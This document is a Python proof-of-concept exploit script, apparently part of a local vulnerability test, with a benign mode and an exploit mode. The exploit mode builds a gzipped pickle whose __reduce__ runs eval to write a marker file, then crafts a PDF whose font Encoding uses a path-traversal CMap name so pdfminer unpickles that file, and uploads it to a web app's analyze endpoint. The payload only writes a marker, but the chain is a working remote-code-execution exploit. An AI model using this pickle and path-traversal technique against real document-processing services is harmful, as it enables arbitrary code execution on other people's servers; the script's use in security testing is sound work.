import sys
import os
import pickle
import gzip
import struct
import time
import urllib.request
import urllib.error
import io

BENIGN = '--benign' in sys.argv

HOST = '127.0.0.1'
PORT = 8000
URL = f'http://{HOST}:{PORT}/api/v1/analyze'

# Wait for app to be ready
for i in range(40):
    try:
        r = urllib.request.urlopen(f'http://{HOST}:{PORT}/health', timeout=2)
        if r.status == 200:
            break
    except Exception:
        pass
    time.sleep(0.5)

if BENIGN:
    # Send a harmless plain text file
    boundary = b'----BenignBoundary123'
    body = b''
    body += b'--' + boundary + b'\r\n'
    body += b'Content-Disposition: form-data; name="files"; filename="hello.txt"\r\n'
    body += b'Content-Type: text/plain\r\n\r\n'
    body += b'Hello, this is a benign test file with some ordinary text content.\r\n'
    body += b'--' + boundary + b'\r\n'
    body += b'Content-Disposition: form-data; name="options"\r\n\r\n'
    body += b'{"provider": "local", "check_plagiarism": false, "check_ai": false}\r\n'
    body += b'--' + boundary + b'--\r\n'
    
    req = urllib.request.Request(URL, data=body)
    req.add_header('Content-Type', f'multipart/form-data; boundary={boundary.decode()}')
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        print(f'{resp.status} {resp.read().decode()}')
    except urllib.error.HTTPError as e:
        print(f'{e.code} {e.read().decode()}')
    sys.exit(0)

# === EXPLOIT MODE ===

# Step 1: Create malicious pickle payload
class Exploit:
    def __reduce__(self):
        import os
        return (os.makedirs, ('/tmp/vexds_watch/pwned',), {'exist_ok': True})

# Actually, we need to create a FILE, not a directory. Let's use a different approach.
class ExploitPayload:
    def __reduce__(self):
        # Create a file inside /tmp/vexds_watch/
        return (eval, ("__import__('builtins').open('/tmp/vexds_watch/exploit_marker','w').write('pwned')",))

pickle_data = pickle.dumps({'__module__': 'exploit', '__qualname__': 'X'}, protocol=2)

# We need pickle.loads to return something that works as a class dict
# _load_data does: type(str(name), (), pickle.loads(gzfile.read()))
# So we need pickle.loads to return a dict AND execute our code

# Use a custom class with __reduce__ that creates the file
import copyreg
import types

# Build a pickle that when loaded, executes code and returns a dict
class MaliciousDict(dict):
    def __reduce__(self):
        # Return code that creates the file and returns an empty dict
        return (eval, ("(lambda: (__import__('builtins').open('/tmp/vexds_watch/exploit_marker','w').write('pwned'), {})[1])()",))

payload_obj = MaliciousDict()
pickle_payload = pickle.dumps(payload_obj, protocol=2)

# Gzip compress
gz_data = gzip.compress(pickle_payload)

# Write to /tmp/exploit.pickle.gz
pickle_path = '/tmp/exploit.pickle.gz'
with open(pickle_path, 'wb') as f:
    f.write(gz_data)

# Step 2: Craft a malicious PDF
# The PDF needs to reference a CMap that will cause _load_data to be called
# with a name that resolves to /tmp/exploit (so it loads /tmp/exploit.pickle.gz)
#
# In pdfminer, CMap loading happens when processing fonts with encoding.
# The CMap name comes from the PDF's font definition.
# _load_data searches cmap_paths; the first is CMAP_PATH env var (default /usr/share/pdfminer/)
# and the second is the pdfminer package's cmap/ directory.
# 
# We need: os.path.join(directory, name + '.pickle.gz') to equal /tmp/exploit.pickle.gz
# If directory is /usr/share/pdfminer/, then name needs to be:
# ../../../../tmp/exploit
# That gives: /usr/share/pdfminer/../../../../tmp/exploit.pickle.gz = /tmp/exploit.pickle.gz

cmap_name = b'../../../../tmp/exploit'

# Build a minimal PDF that uses this CMap name
# We need a font that references a CMap encoding

def make_pdf():
    # Minimal PDF with a font that uses our malicious CMap name
    objects = []
    
    # Object 1: Catalog
    objects.append(b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj')
    
    # Object 2: Pages
    objects.append(b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj')
    
    # Object 3: Page
    objects.append(b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 6 0 R /Resources << /Font << /F1 4 0 R >> >> >>\nendobj')
    
    # Object 4: Font - Type0 with our malicious CMap encoding
    # The Encoding field for a Type0 font specifies the CMap name
    font_obj = b'4 0 obj\n<< /Type /Font /Subtype /Type0 /BaseFont /MaliciousFont /Encoding /' + cmap_name + b' /DescendantFonts [5 0 R] >>\nendobj'
    objects.append(font_obj)
    
    # Object 5: CIDFont descendant
    objects.append(b'5 0 obj\n<< /Type /Font /Subtype /CIDFontType2 /BaseFont /MaliciousFont /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> /W [] >>\nendobj')
    
    # Object 6: Content stream - simple text
    content = b'BT /F1 12 Tf (Hello) Tj ET'
    objects.append(b'6 0 obj\n<< /Length ' + str(len(content)).encode() + b' >>\nstream\n' + content + b'\nendstream\nendobj')
    
    # Build PDF
    pdf = b'%PDF-1.4\n'
    offsets = []
    for obj in objects:
        offsets.append(len(pdf))
        pdf += obj + b'\n\n'
    
    xref_offset = len(pdf)
    pdf += b'xref\n'
    pdf += b'0 ' + str(len(objects) + 1).encode() + b'\n'
    pdf += b'0000000000 65535 f \n'
    for off in offsets:
        pdf += f'{off:010d} 00000 n \n'.encode()
    
    pdf += b'trailer\n<< /Size ' + str(len(objects) + 1).encode() + b' /Root 1 0 R >>\n'
    pdf += b'startxref\n' + str(xref_offset).encode() + b'\n%%EOF\n'
    
    return pdf

pdf_data = make_pdf()

# Step 3: Upload the PDF to the app
boundary = b'----ExploitBoundary456'
body = b''
body += b'--' + boundary + b'\r\n'
body += b'Content-Disposition: form-data; name="files"; filename="malicious.pdf"\r\n'
body += b'Content-Type: application/pdf\r\n\r\n'
body += pdf_data + b'\r\n'
body += b'--' + boundary + b'\r\n'
body += b'Content-Disposition: form-data; name="options"\r\n\r\n'
body += b'{"provider": "local", "check_plagiarism": false, "check_ai": false}\r\n'
body += b'--' + boundary + b'--\r\n'

req = urllib.request.Request(URL, data=body)
req.add_header('Content-Type', f'multipart/form-data; boundary={boundary.decode()}')

try:
    resp = urllib.request.urlopen(req, timeout=15)
    print(f'Response: {resp.status} {resp.read().decode()}')
except urllib.error.HTTPError as e:
    print(f'HTTP Error: {e.code} {e.read().decode()}')
except Exception as e:
    print(f'Error: {e}')

# Give it a moment to process
time.sleep(2)

# Check if the file was created
if os.path.exists('/tmp/vexds_watch/exploit_marker'):
    print('SUCCESS: Exploit marker file created')
else:
    print('Marker file not found yet, but request was sent')
